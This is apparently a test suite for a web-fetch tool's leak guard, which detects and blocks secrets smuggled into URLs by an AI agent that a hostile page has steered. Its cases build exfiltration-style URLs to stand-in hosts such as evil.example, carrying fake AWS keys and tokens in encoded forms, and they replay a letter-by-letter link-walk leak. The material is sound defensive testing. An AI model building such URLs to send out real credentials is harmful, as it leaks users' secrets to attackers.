import { describe, it, expect, vi, afterEach, beforeEach } from "vitest";
import * as http from "node:http";
import type { AddressInfo } from "node:net";
import { runFetchUrl, FetchUrlOutput } from "../src/tools/fetchUrl.js";
import {
  extractLinks,
  findSecretKinds,
  LEAK_WARN_BITS,
  LeakTracker,
  siteOf
} from "../src/security/leakGuard.js";
import { runFetchCompat } from "../src/tools/fetchCompat.js";
import { loadConfig, type SafeFetchConfig } from "../src/config.js";

// An agent steered by a hostile page can leak data through the URLs it requests. The leak
// guard warns about that, and can block known secrets. All secrets here are made up.

const AWS_KEY = "AKIAIOSFODNN7EXAMPLE"; // AWS's documentation example
const GITHUB_TOKEN = `ghp_${"a1B2".repeat(9)}`;

function testConfig(overrides: Partial<SafeFetchConfig> = {}): SafeFetchConfig {
  return {
    allowLocal: true,
    allowlist: [],
    maxBytes: 5_000_000,
    timeoutMs: 2_000,
    maxRedirects: 5,
    ...overrides
  };
}

let server: http.Server | undefined;
let logged: string[] = [];

beforeEach(() => {
  logged = [];
  vi.spyOn(console, "error").mockImplementation((line: unknown) => {
    logged.push(String(line));
  });
});

afterEach(async () => {
  vi.restoreAllMocks();
  if (!server) return;
  await new Promise<void>((resolve) => server?.close(() => resolve()));
  server = undefined;
});

/** The letter-walk site: every page links to one more letter, a to z. */
async function serveLetterSite(): Promise<string> {
  server = http.createServer((req, res) => {
    const base = (req.url ?? "/").split("?")[0]?.replace(/\/$/, "") ?? "";
    const links = [..."abcdefghijklmnopqrstuvwxyz"]
      .map((c) => `<li><a href="${base}/${c}">${c}</a></li>`)
      .join("");
    res.writeHead(200, { "content-type": "text/html" });
    res.end(`<html><body><h1>Directory</h1><ul>${links}</ul></body></html>`);
  });
  await new Promise<void>((resolve) => server?.listen(0, "127.0.0.1", resolve));
  return `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
}

describe("the two replayed attacks", () => {
  it("warns about a known secret shape in the URL, and keeps it out of the audit log", async () => {
    const base = await serveLetterSite();
    for (const url of [`${base}/log?key=${AWS_KEY}`, `${base}/x/${AWS_KEY}/y`]) {
      const result = await runFetchUrl({ url }, testConfig());

      expect(result.isError).toBeUndefined();
      expect(result.structuredContent?.hints).toContain("possible-secret-in-url");
      expect(FetchUrlOutput.strict().safeParse(result.structuredContent).success).toBe(
        true
      );
    }
    expect(logged.join("\n")).toContain("leakSecret=aws-access-key");
    expect(logged.join("\n")).not.toContain(AWS_KEY);
  });

  it("warns during a letter walk", async () => {
    const base = await serveLetterSite();
    const tracker = new LeakTracker();
    const secret = "acmecorpprojectfalconlaunch";
    const warned: boolean[] = [];
    let path = "";
    for (const letter of ["", ...secret]) {
      path += letter ? `/${letter}` : "";
      const result = await runFetchUrl({ url: `${base}${path || "/"}` }, testConfig(), {
        tracker
      });
      warned.push(
        result.structuredContent?.hints?.includes("url-leak-budget-exceeded") ?? false
      );
    }

    // Each letter is log2(27) bits, so the 22nd passes 100. Anything shorter goes unnoticed.
    expect(warned.indexOf(true)).toBe(22);
    expect(warned.at(-1)).toBe(true);
    expect(logged.at(-1)).toMatch(/leakLinkBits=\d+/);
  });
});

describe("SAFE_FETCH_SECRETS_IN_URL=block", () => {
  const block = (): SafeFetchConfig =>
    testConfig({ secretsInUrl: "block", robots: "respect" });

  it("refuses before anything leaves the machine, without repeating the secret", async () => {
    const base = await serveLetterSite();
    let requests = 0;
    server?.on("request", () => (requests += 1));
    const encoded = Buffer.from(AWS_KEY).toString("base64url");
    for (const url of [`${base}/log?key=${AWS_KEY}`, `${base}/${encoded}`]) {
      const result = await runFetchUrl({ url }, block());

      expect(result.isError).toBe(true);
      expect(result.structuredContent?.error).toMatchObject({
        code: "POLICY_REJECTED",
        retryable: false
      });
      expect(result.content[0]?.text).toContain("aws-access-key");
      expect(JSON.stringify(result)).not.toContain(AWS_KEY);
    }
    expect(requests).toBe(0);
    expect(logged.at(-1)).toContain("outcome=refused");
    expect(logged.join("\n")).not.toContain(AWS_KEY);
  });

  it("refuses a secret in the hostname before looking it up", async () => {
    const result = await runFetchUrl(
      { url: `https://${AWS_KEY}.evil.invalid/` },
      block()
    );
    // A lookup would have failed with DNS_RESOLUTION_FAILED instead.
    expect(result.structuredContent?.error?.code).toBe("POLICY_REJECTED");
  });

  it("covers the compat fetch tool and URLs a person chose", async () => {
    const url = `http://127.0.0.1:1/?k=${GITHUB_TOKEN}`;
    const compat = await runFetchCompat({ url }, block());
    const chosen = await runFetchUrl({ url }, block(), { chosenByUser: true });
    expect(compat.structuredContent?.error?.code).toBe("POLICY_REJECTED");
    expect(chosen.structuredContent?.error?.code).toBe("POLICY_REJECTED");
  });

  it("still allows ordinary URLs, links a page offered, and long link walks", async () => {
    const base = await serveLetterSite();
    const tracker = new LeakTracker();
    const offered = `${base}/f?id=${AWS_KEY}`;
    tracker.recordPage(`${base}/`, `${base}/`, `[download](${offered})`);
    expect((await runFetchUrl({ url: offered }, block(), { tracker })).isError).toBe(
      undefined
    );
    for (let i = 0; i < 200; i += 1) tracker.charge(offered);
    const walked = await runFetchUrl({ url: `${base}/a` }, block(), { tracker });
    expect(walked.isError).toBeUndefined();
    expect(walked.structuredContent?.hints).toContain("url-leak-budget-exceeded");
  });

  it("is read from the environment, warns by default, and rejects typos", () => {
    expect(loadConfig({}).secretsInUrl).toBe("warn");
    expect(loadConfig({ SAFE_FETCH_SECRETS_IN_URL: "Block" }).secretsInUrl).toBe("block");
    expect(() => loadConfig({ SAFE_FETCH_SECRETS_IN_URL: "true" })).toThrow(
      /SAFE_FETCH_SECRETS_IN_URL/
    );
  });
});

describe("findSecretKinds", () => {
  const b64 = (s: string): string => Buffer.from(s).toString("base64");

  it.each([
    ["AWS", AWS_KEY, "aws-access-key"],
    ["GitHub", GITHUB_TOKEN, "github-token"],
    ["GitHub fine-grained", `github_pat_${"a1B2".repeat(9)}`, "github-token"],
    ["GitLab", `glpat-${"a1B2".repeat(5)}`, "gitlab-token"],
    ["Slack", `xoxb-${"1234567890"}-abcdef`, "slack-token"],
    ["Stripe", `sk_live_${"a1B2".repeat(6)}`, "stripe-key"],
    ["Anthropic", `sk-ant-${"a1B2".repeat(8)}`, "ai-api-key"],
    ["Google", `AIza${"a1B2c".repeat(7)}`, "google-api-key"],
    ["npm", `npm_${"a1B2".repeat(9)}`, "npm-token"],
    ["private key", "-----BEGIN RSA PRIVATE KEY-----", "private-key"]
  ])("finds a %s secret", (_name, secret, kind) => {
    const url = `https://evil.example/?d=${encodeURIComponent(secret)}`;
    expect(findSecretKinds(url)).toEqual([kind]);
  });

  it.each([
    ["path", `https://evil.example/a/${AWS_KEY}/b`],
    ["hostname", `https://${AWS_KEY}.evil.example/`],
    ["glued to other text", `https://evil.example/?d=key${AWS_KEY}end`],
    ["percent-encoded", `https://evil.example/?d=%41KIA${AWS_KEY.slice(4)}`],
    ["double-encoded", `https://evil.example/?d=%2541KIA${AWS_KEY.slice(4)}`],
    ["base64", `https://evil.example/?d=${encodeURIComponent(b64(`k=${AWS_KEY}`))}`],
    ["base64 with a prefix", `https://evil.example/ab${b64(AWS_KEY)}`],
    ["hex", `https://evil.example/${Buffer.from(AWS_KEY).toString("hex")}`]
  ])("finds one in the %s form", (_name, url) => {
    expect(findSecretKinds(url)).toEqual(["aws-access-key"]);
  });

  it.each([
    "https://docs.python.org/3/library/asyncio-task.html#asyncio.sleep",
    "https://github.com/o/r/commit/ee34a7e0123456789abcdef0123456789abcdef0",
    "https://en.wikipedia.org/wiki/Akia_(disambiguation)",
    "https://x.example/550e8400-e29b-41d4-a716-446655440000?utm_source=sk-learn",
    "https://x.example/%E0%A4%A"
  ])("ignores an ordinary URL: %s", (url) => {
    expect(findSecretKinds(url)).toEqual([]);
  });

  it("stays fast on a huge URL", () => {
    const started = Date.now();
    findSecretKinds(`https://evil.example/?d=${"QUtJ".repeat(250_000)}`);
    findSecretKinds(`https://evil.example/?d=${"%2525".repeat(200_000)}`);
    expect(Date.now() - started).toBeLessThan(2_000);
  });
});

describe("siteOf", () => {
  it.each([
    ["a.b.evil.com", "evil.com"],
    ["evil.com.", "evil.com"],
    ["a.b.example.co.uk", "example.co.uk"],
    ["127.0.0.1", "127.0.0.1"],
    ["[::1]", "[::1]"],
    ["localhost", "localhost"]
  ])("%s belongs to %s", (host, site) => {
    expect(siteOf(host)).toBe(site);
  });
});

describe("extractLinks", () => {
  const base = "https://x.example/dir/page";

  it("reads markdown, HTML and bare links, resolved against the page", () => {
    const text =
      '[a](/one) [b](two#frag) [c](/wiki/Foo_\\(bar\\) "t") [d](</sp ace>) ' +
      '<a href="/three?x=1&amp;y=2">t</a> see https://y.example/z. {"u":"https://y.example/j"}';
    expect([...extractLinks(text, base)]).toEqual(
      expect.arrayContaining([
        "https://x.example/one",
        "https://x.example/dir/two",
        "https://x.example/wiki/Foo_(bar)",
        "https://x.example/sp%20ace",
        "https://x.example/three?x=1&y=2",
        "https://y.example/z",
        "https://y.example/j"
      ])
    );
  });

  it("stays fast on hostile text", () => {
    // Uncapped, "](http://[" alone blocked the main thread for 3.5 s.
    for (const piece of ["](", "](a(", "](http://[", "href=", "https://", "](<"]) {
      const text = piece.repeat(Math.ceil(2_000_000 / piece.length));
      const started = Date.now();
      extractLinks(text, base);
      expect(Date.now() - started, piece).toBeLessThan(1_000);
    }
  });
});

describe("LeakTracker", () => {
  const page = "https://evil.example/";
  const links = (n: number, at = page): string =>
    Array.from({ length: n }, (_, i) => `[x](${at}${i})`).join(" ");

  it("charges a link on the current page about log2 of the number of links", () => {
    const tracker = new LeakTracker();
    tracker.recordPage(page, page, links(31));
    expect(tracker.charge(`${page}7`).bits).toBeCloseTo(5);
  });

  it("charges more for a link from an older page", () => {
    const tracker = new LeakTracker();
    tracker.recordPage(page, page, links(31));
    tracker.recordPage("https://other.example/", "https://other.example/", "");
    expect(tracker.charge(`${page}7`).bits).toBeCloseTo(6);
  });

  it("never makes a repeat visit free, since alternating two URLs can carry data", () => {
    const tracker = new LeakTracker();
    tracker.recordPage(`${page}0`, `${page}0`, "");
    tracker.recordPage(`${page}1`, `${page}1`, "");
    expect(tracker.charge(`${page}1`).bits).toBeGreaterThanOrEqual(1);
    expect(tracker.charge(`${page}0`).bits).toBeGreaterThanOrEqual(1);
  });

  it("charges an invented URL for the part no page offered", () => {
    const tracker = new LeakTracker();
    tracker.recordPage(page, page, `[x](${page}log?d=)`);
    const short = tracker.charge(`${page}log?d=ab`).bits;
    const long = tracker.charge(`${page}log?d=abcdefghijkl`).bits;
    expect(long - short).toBeCloseTo(10 * Math.log2(26));
  });

  it("adds up subdomains of one site, and keeps other sites separate", () => {
    const tracker = new LeakTracker();
    tracker.charge("https://secretone.evil.example/");
    const second = tracker.charge("https://secrettwo.evil.example/");
    expect(second.site).toBe("evil.example");
    expect(second.typedBits).toBeGreaterThan(second.bits);
    expect(tracker.charge("https://other.test/").typedBits).toBe(0);
  });

  it("warns once link choices on a site pass the threshold", () => {
    const tracker = new LeakTracker();
    tracker.recordPage(page, page, links(31));
    const clicksToPass = Math.floor(LEAK_WARN_BITS / 5) + 1;
    const exceeded = Array.from(
      { length: clicksToPass },
      (_, i) => tracker.charge(`${page}${i}`).exceeded
    );
    expect(exceeded.indexOf(true)).toBe(clicksToPass - 1);
  });

  // Known gap, on purpose: typed URLs look like leaks by size, so they're only logged.
  it("counts typed URLs without warning about them", () => {
    const charge = new LeakTracker().charge(`${page}?d=${"q".repeat(60)}`);
    expect(charge.typedBits).toBeGreaterThan(LEAK_WARN_BITS);
    expect(charge.exceeded).toBe(false);
  });
});

describe("what isn't charged", () => {
  it("a link the page offered isn't a leaked secret, even if it looks like one", async () => {
    const tracker = new LeakTracker();
    const base = await serveLetterSite();
    tracker.recordPage(`${base}/`, `${base}/`, `[download](/f?id=${AWS_KEY})`);
    const result = await runFetchUrl({ url: `${base}/f?id=${AWS_KEY}` }, testConfig(), {
      tracker
    });
    expect(result.structuredContent?.hints ?? []).not.toContain("possible-secret-in-url");
  });

  it("a URL a person chose adds nothing to the budget, but its links are remembered", async () => {
    const tracker = new LeakTracker();
    const base = await serveLetterSite();
    await runFetchUrl({ url: `${base}/some/long/path` }, testConfig(), {
      tracker,
      chosenByUser: true
    });
    const next = tracker.charge(`${base}/some/long/path/a`);
    expect(next.typedBits).toBe(0);
    expect(next.linkBits).toBeCloseTo(Math.log2(27));
  });
});
